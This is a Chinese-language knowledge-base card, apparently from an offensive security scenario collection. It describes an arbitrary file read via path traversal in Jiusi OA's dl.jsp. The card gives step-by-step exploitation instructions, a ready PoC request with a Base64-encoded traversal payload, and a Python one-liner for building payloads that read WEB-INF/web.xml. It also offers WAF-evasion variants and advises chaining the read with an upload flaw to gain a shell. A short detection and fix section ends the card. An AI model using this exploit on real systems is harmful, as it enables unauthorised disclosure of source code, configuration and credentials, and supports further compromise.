---
id: web-generic-file-inclusion-jiusi-oa-dl-jsp-query-base64-filename-traversal
title: 九思OA dl.jsp 整段 query Base64 解码后 FileName 未校验：路径穿越任意文件读取
type: scenario
domain: web
path: web/generic/file-inclusion
technique: jiusi-oa-dl-jsp-base64-query-filename-traversal
tags:
- java
- jsp
- oa
- path-traversal
- arbitrary-file-read
- base64
- waf-bypass
- servlet-filter
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1123
  verified_at: '2026-12-13T06:17:16+08:00'
  notes: 已对照原文全文与10张图核对：web.xml CheckFilter映射*.jsp/*.do、大if用&&串联排除项、RTXLogin.jsp/umperrorMsg.jsp资产200、dl.jsp整段query经BASE64DecoderNoBR解码、path循环删../而FileName未过滤直接拼new File(getRealPath("/upload/")+"/"+path+"/"+FileName)、FileInputStream输出、实测GET返回200 Content-Type csv Content-Length 5994的dl.jsp源码，均与图文一致；无比赛名；原文未标注受影响版本未填affected_versions；未在本机执行PoC
url: /docs/web/generic/file-inclusion/web-generic-file-inclusion-jiusi-oa-dl-jsp-query-base64-filename-traversal/
draft: false
kb_aliases:
- 九思OA 任意文件读取
- jsoa dl.jsp
- BASE64DecoderNoBR
- FileName 路径穿越
- query 整体 Base64 绕 WAF
- path 过滤 FileName 放行
---

## 一句话结论

九思OA（jsoa）的 `dl.jsp` 把整段 query string 交给 `com.js.util.util.BASE64.BASE64DecoderNoBR` 解码后再按 `&path`/`&FileName` 等关键字截取参数；下载前只对 `path` 循环删除 `../`，对 `FileName` 不做任何处理，最终 `new File(getRealPath("/upload/") + "/" + path + "/" + FileName)` 并 `FileInputStream` 输出，攻击者用 `FileName=../../../dl.jsp` 这类值即可穿越出上传目录，读取 Web 目录内任意文件（含 JSP 源码、WEB-INF 配置）；整段 query 的 Base64 编码同时让 `../`、文件名等特征不落明文，可绕过按明文匹配的 WAF。

## 原理

- **入口可达性**：`web.xml` 把 `CheckFilter` 映射到 `*.jsp` 与 `*.do`。该过滤器把"跳登录页"写成一个大 `if`：`servletPath != null && session != null && session.getAttribute("userId") == null && servletPath.indexOf("login.jsp") == -1 && ... && servletPath.indexOf("recallPasswordAjax.jsp") == -1`，所有排除项用 `&&` 串联——任何一个条件不成立（命中排除列表中的路径子串、或会话条件不满足）都不会 `sendRedirect("/jsoa/login.jsp")`，而进入 else 分支做参数过滤/管理接口权限判断，并不强制登录。文章据此直接实测资产，确认 `RTXLogin.jsp`、`umperrorMsg.jsp` 等排除列表里的页面未认证返回 200；随后在这些可访问的 JSP 中定位到 `dl.jsp` 的读取逻辑。
- **整段 query Base64**：`dl.jsp` 第一行即 `String _queryString = request.getQueryString(); String queryString = "&" + BASE64.BASE64DecoderNoBR(_queryString);`，之后用 `indexOf("&informationId")`、`indexOf("&path")`、`indexOf("&FileName")`、`indexOf("&name")`、`indexOf("&moduleCode")` 加 `substring` 手工切分参数。所有参数都藏在 Base64 文本里，WAF 看不到 `../`、`WEB-INF`、`.jsp` 等关键字；自定义 `BASE64DecoderNoBR` 只是去除换行的 Base64 解码，不是安全校验。
- **非对称过滤（根因）**：拿到 `path` 后代码执行 `while (path.indexOf("../") >= 0) path = path.replace("../", "");`，但 `FileName` 只参与了 `FileName.substring(4,5).equals("_")` 的前缀判断（决定 `path = "0000/" + path` 还是 `path = FileName.substring(0,4) + "/" + path`），之后原样使用；`name` 只用于 `Content-Disposition` 显示名。
- **危险拼接**：`filepath = HSR.getRealPath("/upload/") + "/" + path + "/"`，反斜杠替换为 `/`；随后 `java.io.File file = new java.io.File(filepath + FileName)`。`path` 里的 `../` 已被删掉，但 `FileName` 里的 `../../../` 在 `new File` 打开时被文件系统规范化，跳出 `upload` 目录，`FileInputStream` + `BufferedInputStream` 将目标文件原样写入 `response.getOutputStream()`（`Content-Type: csv`）。
- **为什么成立**：删除字符串 `../` 是黑名单式净化，只要存在另一个未净化的参数就会被绕过；这里的 `path` 只是"目录参数"，真正的文件名 `FileName` 才是穿越载体。Base64 编码整段 query 让攻击串在 HTTP 层不可见，进一步降低被 WAF/日志规则拦截的概率。
- **集群分支**：若 `SystemCommon.getUseClusterServer() == 1`，`dl.jsp` 会把原始 query 重定向到 `<clusterServerUrl>/download_f.jsp?<query>`，是同一 Base64 参数解析链的另一入口，可等同测试。

## 触发条件

- 目标部署九思OA（jsoa），`dl.jsp` 可达；该 OA 的 `CheckFilter` 鉴权条件存在 `&&` 逻辑缺陷，历史资产中多个 JSP 可未认证访问（原文以资产实测确认可访问性）。
- 服务端按 `BASE64DecoderNoBR` 解码整段 query，参数以 `&FileName=`/`&path=` 形式位于解码后的字符串中。
- 下载路径由 `realPath("/upload/")` 与 `path`、`FileName` 直接拼接，`FileName` 未做 `../`、`..\` 或 `getCanonicalPath` 校验。
- Web 进程对目标文件有读权限（读取 WEB-INF/classes 配置、系统文件均以进程权限为准）。

## 利用步骤

1. 确认 `/jsoa/dl.jsp` 可达：该 OA 过滤器对排除路径不跳登录，直接请求观察是否返回页面而非 302 到 `login.jsp`。
2. 构造解码后的参数串，以 `&` 开头，例如 `&FileName=../../../dl.jsp&path=/aaa`；`path` 任意填无害目录，`FileName` 放穿越路径。
3. 对整段参数串做 Base64（标准 Base64；自定义解码器只是忽略换行），拼到 URL：`GET /jsoa/dl.jsp?<base64>`。
4. 观察响应：`Content-Type: csv`、`Content-Length` 非 0 且内容为目标文件；读 `dl.jsp` 自身可作为无副作用验证（原文响应 5994 字节，返回的就是 `dl.jsp` 源码）。
5. 调整 `FileName` 的 `../` 层数读取 WEB-INF/web.xml、classes 下的数据库/接口配置、日志、系统文件；如 `name` 参数存在，可同时控制 `Content-Disposition` 中的显示文件名。
6. 若目标启用集群模式而被重定向到 `download_f.jsp`，把同样的 Base64 query 提交给该入口测试。

## PoC

解码后的参数串：

```text
&FileName=../../../dl.jsp&path=/aaa
```

Base64（与原请求一致）：

```text
JkZpbGVOYW1lPS4uLy4uLy4uL2RsLmpzcCZwYXRoPS9hYWE=
```

请求：

```http
GET /jsoa/dl.jsp?JkZpbGVOYW1lPS4uLy4uLy4uL2RsLmpzcCZwYXRoPS9hYWE= HTTP/1.1
Host: target
User-Agent: Mozilla/5.0
Accept: */*
```

响应（原文实测）：HTTP/1.1 200，`Content-Type: csv`，`Content-Length: 5994`，响应体即 `/jsoa/dl.jsp` 的 JSP 源码。读取其它文件只需替换解码串中的 `FileName`：

```bash
python -c "import base64;print(base64.b64encode(b'&FileName=../../../../WEB-INF/web.xml&path=/aaa').decode())"
```

## 变体与关联

- **单参数 Base64 与整段 query Base64 的区别**：本卡编码的是整段 query（多个参数一起藏在 Base64 里），与仅对 `fileName` 参数做 Base64 的下载接口不同；但绕过原理一致：编码不改变解码后的穿越语义，只隐藏特征（参见 [[web-generic-file-inclusion-base64-filename-traversal-download]]）。
- **非对称过滤**：`path` 过滤而 `FileName` 放行是常见模式；遇到成对参数时逐个确认哪个真正进入 `File`/`FileInputStream`，不要只测被过滤的那个。
- **同产品关联**：[[web-generic-file-upload-jiusi-oa-upload-jsp-path-backslash-traversal-jspx]]（同 OA 的 `upload.jsp` 用 `..\` 反斜杠穿越 + jspx 黑名单绕过 getshell）；本卡是读取侧，两者可组合：先读配置文件拿数据库/后台凭据，再视权限走上传或其它入口。
- **过滤器逻辑关联**：[[web-generic-auth-oa-downloadfilter-protectfilter-path-substring-bypass]]（OA 过滤器用 `indexOf` 子串做登录/SQLi 白名单被 `;common.js` 等绕过的同族问题）；本卡 `CheckFilter` 的 `&&` 串联排除项同样属于"路径子串命中即放行"。
- **变体**：Windows 目标可用 `..\`；若 WAF 会解码 Base64，可再套一层 Base64/URL 编码或改用集群入口；`FileName` 前缀 `_` 分支会改变 `path` 拼接，测试时可带上不同第 5 个字符观察路径行为。

## 检测与防御

- **检测**：`dl.jsp` 的 query 是 Base64 且解码后含 `../`、`FileName`、`path`、`WEB-INF` 等特征；下载响应出现 JSP/XML/properties 源码或非上传目录文件；同一来源连续读取多个配置/系统路径；未认证请求直接访问 `dl.jsp` 返回 200。
- **修复**：`FileName` 只取 basename（拒绝 `/`、`\`、`..`），`path` 用白名单枚举或 ID 映射；最终 `File.getCanonicalPath()` 必须以上传根目录的 canonical 路径为前缀，否则拒绝。
- **修复鉴权**：`CheckFilter` 不要用 `indexOf` 子串 + `&&` 串联判断登录跳转，改用规范化后的 servletPath 精确匹配或白名单前缀，并在过滤链中对所有动态 JSP 强制登录态。
- **加固**：Base64 不是安全边界，WAF 会对编码内容解码检查；上传目录与 Web 目录分离、配置从 webroot 移出；Web 进程最小权限运行。
